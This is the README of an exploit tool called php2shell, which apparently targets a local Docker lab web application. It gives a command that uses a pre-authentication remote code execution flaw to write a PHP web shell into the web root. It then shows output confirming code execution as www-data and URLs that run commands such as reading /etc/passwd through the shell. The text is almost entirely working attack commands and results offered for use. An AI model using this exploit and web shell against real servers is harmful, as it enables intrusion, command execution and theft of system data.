# php2shell

Requires `python3`.

## Usage

```bash
docker compose up --build -d

python3 php2shell/tools/php2shell_auto.py -u http://127.0.0.1:8080 \
  -c "printf '<?php system(\$_GET[\"c\"]); ?>' > /var/www/html/shell.php; id"
```

This prints a php file to `/shell.php` that receives a command via the `c` query param and executes it in a shell!

Once the exploit command prints:

```text
╭─ RESULT ─────────────────────────────────────────────────────────╮
│ PRE-AUTH RCE CONFIRMED                                           │
│ uid=33(www-data) gid=33(www-data) groups=33(www-data)            │
╰──────────────────────────────────────────────────────────────────╯
```

You can visit any of these and see the output of the command in the HTML:

<http://127.0.0.1:8080/shell.php?c=id>
<http://127.0.0.1:8080/shell.php?c=whoami>
<http://127.0.0.1:8080/shell.php?c=cat+/etc/passwd>

You can also replace any of those commands with your own command. If it's in the Docker container and it exits, you'll see what it printed to `stdout`.
